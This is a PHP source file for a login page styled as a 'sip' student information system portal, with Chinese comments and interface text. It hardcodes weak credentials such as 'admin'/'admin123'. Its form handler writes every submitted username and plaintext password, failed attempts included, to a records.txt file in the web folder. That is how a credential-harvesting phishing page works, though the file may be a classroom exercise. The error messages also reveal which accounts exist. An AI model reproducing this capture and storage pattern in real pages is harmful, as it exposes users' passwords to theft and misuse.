<?php
session_start();
date_default_timezone_set("Asia/Taipei"); // 設定為台灣時區

// 處理登出動作
if (isset($_GET['logout'])) {
    session_destroy();
    header("Location: left.php");
    exit;
}

$error_msg = "";

// 設定預設測試帳號密碼
$valid_users = [
    "B11313074" => "123456",
    "admin"     => "admin123"
];

// 處理表單送出
if ($_SERVER["REQUEST_METHOD"] == "POST") {
    $username = trim($_POST['username'] ?? '');
    $password = trim($_POST['password'] ?? '');
    $time = date("Y-m-d H:i:s");

    // 判斷登入結果
    if (!array_key_exists($username, $valid_users)) {
        $error_msg = "【後台提示】登入失敗：查無此帳號（" . htmlspecialchars($username) . "）";
        $status = "失敗 (查無帳號)";
    } elseif ($valid_users[$username] !== $password) {
        $error_msg = "【後台提示】登入失敗：密碼錯誤！";
        $status = "失敗 (密碼錯誤)";
    } else {
        $_SESSION['user'] = $username;
        $status = "登入成功";
    }

    // 將輸入的帳號與密碼記錄到同資料夾的 records.txt 檔案中
    $record_line = "時間: {$time} | 帳號: {$username} | 密碼: {$password} | 狀態: {$status}" . PHP_EOL;
    file_put_contents(__DIR__ . "/records.txt", $record_line, FILE_APPEND | LOCK_EX);
}
?>

<!DOCTYPE html>
<html lang="zh-Hant">
<head>
  <meta charset="UTF-8">
  <style>
    body {
      font-family: "Microsoft JhengHei", sans-serif;
      background-color: #f4f6f9;
      padding: 15px;
      margin: 0;
    }
    .login-box {
      background: #ffffff;
      border: 1px solid #ddd;
      border-radius: 6px;
      padding: 15px;
    }
    h3 {
      margin-top: 0;
      color: #004b87;
      border-bottom: 2px solid #f39800;
      padding-bottom: 6px;
      font-size: 1.1rem;
    }
    .form-group {
      margin-bottom: 12px;
    }
    label {
      display: block;
      font-size: 0.9rem;
      margin-bottom: 4px;
      color: #333;
    }
    input[type="text"],
    input[type="password"] {
      width: 100%;
      padding: 6px;
      box-sizing: border-box;
      border: 1px solid #ccc;
      border-radius: 4px;
    }
    button {
      width: 100%;
      padding: 8px;
      background-color: #004b87;
      color: white;
      border: none;
      border-radius: 4px;
      cursor: pointer;
      font-weight: bold;
    }
    button:hover {
      background-color: #003366;
    }
    .alert-error {
      background-color: #fdecea;
      color: #b71c1c;
      border: 1px solid #f5c6cb;
      border-left: 4px solid #d32f2f;
      padding: 10px;
      border-radius: 4px;
      font-size: 0.85rem;
      margin-bottom: 12px;
      line-height: 1.4;
    }
    .welcome {
      color: #2e7d32;
      font-weight: bold;
      margin-bottom: 10px;
    }
  </style>
</head>
<body>

<div class="login-box">
  <?php if (isset($_SESSION['user'])): ?>
    <h3>個人資訊</h3>
    <p class="welcome">歡迎回來，<?php echo htmlspecialchars($_SESSION['user']); ?>！</p>
    <p style="font-size: 0.85rem; color: #555;">身分：在校學生</p>
    <a href="left.php?logout=1"><button type="button" style="background-color: #d9534f;">登出系統</button></a>
  <?php else: ?>
    <h3>sip學生資訊系統</h3>

    <?php if ($error_msg !== ""): ?>
      <div class="alert-error">
        <?php echo $error_msg; ?>
      </div>
    <?php endif; ?>

    <form method="POST" action="left.php">
      <div class="form-group">
        <label for="username">帳號（學號）</label>
        <input type="text" id="username" name="username" placeholder="請輸入學號" required>
      </div>
      <div class="form-group">
        <label for="password">密碼</label>
        <input type="password" id="password" name="password" placeholder="請輸入密碼" required>
      </div>
      <button type="submit">登入</button>
    </form>
  <?php endif; ?>
</div>

</body>
</html>